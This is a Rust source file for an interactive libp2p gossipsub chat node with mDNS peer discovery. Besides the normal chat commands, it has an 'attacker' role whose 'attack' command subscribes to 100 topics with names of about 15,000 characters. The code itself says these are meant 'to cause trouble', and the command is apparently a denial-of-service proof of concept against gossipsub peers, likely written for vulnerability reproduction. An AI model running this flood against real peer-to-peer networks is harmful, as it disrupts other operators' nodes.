use std::{
    collections::hash_map::DefaultHasher,
    error::Error,
    hash::{Hash, Hasher},
    time::Duration,
};

use crate::Role::Attacker;
use clap::{Parser, ValueEnum};
use futures::stream::StreamExt;
use gossipsub::Behaviour;
use libp2p::gossipsub::{
    AllowAllSubscriptionFilter, IdentTopic, IdentityTransform, Sha256Topic, Topic,
};
use libp2p::{
    Swarm, SwarmBuilder, gossipsub, mdns, noise,
    swarm::{NetworkBehaviour, SwarmEvent},
    tcp, yamux,
};
use tokio::{io, io::AsyncBufReadExt, select};
use tracing_subscriber::EnvFilter;

// A custom network behaviour combining GossipSub and mDNS.
#[derive(NetworkBehaviour)]
struct MyBehaviour {
    gossipsub: Behaviour<IdentityTransform, AllowAllSubscriptionFilter>,
    mdns: mdns::tokio::Behaviour,
}

fn create_or_subscribe(swarm: &mut Swarm<MyBehaviour>, topic: &str) -> bool {
    if let Err(e) = swarm
        .behaviour_mut()
        .gossipsub
        .subscribe(&Sha256Topic::new(topic))
    {
        false
    } else {
        true
    }
}

#[derive(Parser)]
struct Cli {
    #[arg(long, value_enum)]
    role: Role,
}

#[derive(Clone, ValueEnum, PartialEq, Debug)]
enum Role {
    Attacker,
    Regular,
}

#[tokio::main]
async fn main() -> Result<(), Box<dyn Error>> {
    let args = Cli::parse();

    let _ = tracing_subscriber::fmt()
        .with_env_filter(EnvFilter::from_default_env())
        .try_init();

    tracing::info!(role=?args.role, pid=std::process::id());

    // Large enough to cause trouble
    let long_name = "si".repeat(7_500);

    let mut swarm = libp2p::SwarmBuilder::with_new_identity()
        .with_tokio()
        .with_tcp(
            tcp::Config::default(),
            noise::Config::new,
            yamux::Config::default,
        )?
        .with_quic()
        .with_behaviour(|key| {
            // To content-address message, we can take the hash of message and use it as an ID.
            let message_id_fn = |message: &gossipsub::Message| {
                let mut s = DefaultHasher::new();
                message.data.hash(&mut s);
                gossipsub::MessageId::from(s.finish().to_string())
            };

            // Set a custom gossipsub configuration
            let gossipsub_config = gossipsub::ConfigBuilder::default()
                .heartbeat_interval(Duration::from_secs(10)) // This is set to aid debugging by not cluttering the log space
                .validation_mode(gossipsub::ValidationMode::Strict) // This sets the kind of message validation. The default is Strict (enforce message
                // signing)
                .message_id_fn(message_id_fn) // content-address messages. No two messages of the same content will be propagated.
                .build()
                .map_err(io::Error::other)?; // Temporary hack because `build` does not return a proper `std::error::Error`.

            // build a gossipsub network behaviour
            let gossipsub = Behaviour::new(
                gossipsub::MessageAuthenticity::Signed(key.clone()),
                gossipsub_config,
            )?;

            let mdns =
                mdns::tokio::Behaviour::new(mdns::Config::default(), key.public().to_peer_id())?;
            Ok(MyBehaviour { gossipsub, mdns })
        })?
        .build();

    // Read full lines from stdin
    let mut stdin = io::BufReader::new(io::stdin()).lines();

    // Listen on all interfaces and whatever port the OS assigns
    swarm.listen_on("/ip4/0.0.0.0/udp/0/quic-v1".parse()?)?;
    swarm.listen_on("/ip4/0.0.0.0/tcp/0".parse()?)?;

    println!("Enter messages via STDIN and they will be sent to connected peers using Gossipsub");

    // Kick it off
    loop {
        select! {
            Ok(Some(line)) = stdin.next_line() => {
                // sub: subscribe to new topic, `sub <topic>`
                // unsub: unsubscribe to a subscribed topic, `unsub <topic>`
                // report: dump all peers and topics
                // create: create new topic (same as sub)
                // pub: publish a message, `pub <topic> <message>`
                let parsed_line: Vec<&str> = line.split(' ').collect();
                let command = parsed_line[0];
                match parsed_line.len() {
                    1 => {
                        // Must be report, so we do nothing
                        match command {
                            "report" => {
                                // Dump all peers with their topics
                                let ps = swarm.behaviour().gossipsub.all_peers();
                                for p in ps {
                                    println!("Connected peers:");
                                    println!("Peer: {}", p.0);
                                    println!("Topics: {:?}", p.1)
                                }
                            }
                            "attack" => {
                                if args.role == Attacker {
                                    for i in 0..100 {
                                        let topic = &IdentTopic::new(format!("{i}-{long_name}"));
                                        match swarm.behaviour_mut().gossipsub.subscribe(topic) {
                                            Ok(_result) => {
                                                println!("Topic subscription request sent, topic: {}", topic)
                                            }
                                            Err(e) => {
                                                println!("Error sending topic subscription: {e}");
                                            }
                                        }
                                    }
                                } else {
                                    println!("You're not an attacker.")
                                }
                            }
                            _ => {
                                println!("Command is invalid or wrong set of arguments")
                            }
                        }
                    }
                    2 => {
                        // This is either sub, unsub or create
                        let topic = Some(parsed_line[1]);
                        match command {
                            "sub" => {
                                match topic {
                                    Some(topic) => {
                                        if !create_or_subscribe(&mut swarm, topic) {
                                            println!("Error subscribing to {topic}")
                                        } else {
                                            println!("Subscribed to topic: {topic}")
                                        }
                                    }
                                    None => {
                                        println!("Topic is empty")
                                    }
                                }
                            }
                            "unsub" => {
                                match topic {
                                    Some(topic) => {
                                        if !swarm.behaviour_mut().gossipsub.unsubscribe(&Sha256Topic::new(topic)) {
                                            println!("Error unsubscribing from {topic}")
                                        } else {
                                            println!("Unsubscribed from topic: {topic}")
                                        }
                                    }
                                    None => {
                                        println!("Topic is empty")
                                    }
                                }
                            }
                            "create" => {
                                match topic {
                                    Some(topic) => {
                                        if !create_or_subscribe(&mut swarm, topic) {
                                            println!("Error creating {topic}")
                                        } else {
                                            println!("Created topic: {topic}")
                                        }
                                    }
                                    None => {
                                        println!("Topic is empty")
                                    }
                                }

                            }
                            _ => {
                                println!("Command is invalid or wrong set of arguments")
                            }
                        }
                    }
                    3 => {
                        // This must be a publish
                        let topic = Sha256Topic::new(parsed_line[1]);
                        let message = Some(parsed_line[2]);
                        match command {
                            "pub" => {
                                println!("Publishing a message...");
                                let result = swarm.behaviour_mut().gossipsub.publish(topic, message.unwrap());
                                match result {
                                    Err(e) => {
                                        println!("Couldn't publish message: {e}")
                                    }
                                    Ok(msg_id) => {
                                        println!("Message published. ID: {msg_id}")
                                    }
                                }
                            }

                            _ => {
                                println!("Command is invalid or wrong set of arguments")
                            }
                        }
                    }
                    _ => {
                        println!("Argument length is not valid")
                    }
                }
            }

            event = swarm.select_next_some() => match event {
                SwarmEvent::Behaviour(MyBehaviourEvent::Mdns(mdns::Event::Discovered(list))) => {
                    for (peer_id, _multiaddr) in list {
                        println!("mDNS discovered a new peer: {peer_id}");
                        swarm.behaviour_mut().gossipsub.add_explicit_peer(&peer_id);
                    }
                },
                SwarmEvent::Behaviour(MyBehaviourEvent::Mdns(mdns::Event::Expired(list))) => {
                    for (peer_id, _multiaddr) in list {
                        println!("mDNS discover peer has expired: {peer_id}");
                        swarm.behaviour_mut().gossipsub.remove_explicit_peer(&peer_id);
                    }
                },
                SwarmEvent::Behaviour(MyBehaviourEvent::Gossipsub(gossipsub::Event::Message {
                    propagation_source: peer_id,
                    message_id: id,
                    message,
                })) => println!(
                        "Got message: '{}' with id: {id} from peer: {peer_id}",
                        String::from_utf8_lossy(&message.data),
                    ),
                SwarmEvent::NewListenAddr { address, .. } => {
                    println!("Local node is listening on {address}");
                },
                SwarmEvent::Behaviour(
                    MyBehaviourEvent::Gossipsub(gossipsub::Event::Subscribed {
                        peer_id,topic

                    })) => println!(
                    "++ New subscription. Subscriber: {peer_id}, Topic Hash: {topic}"
                ),
                SwarmEvent::Behaviour(
                    MyBehaviourEvent::Gossipsub(gossipsub::Event::Unsubscribed {
                        peer_id,topic
                    })
                ) => println!(
                    "-- New Unsubscription. Unsubscriber: {peer_id}, Topic Hash: {topic}"
                ),
                _ => {}
            }
        }
    }
}
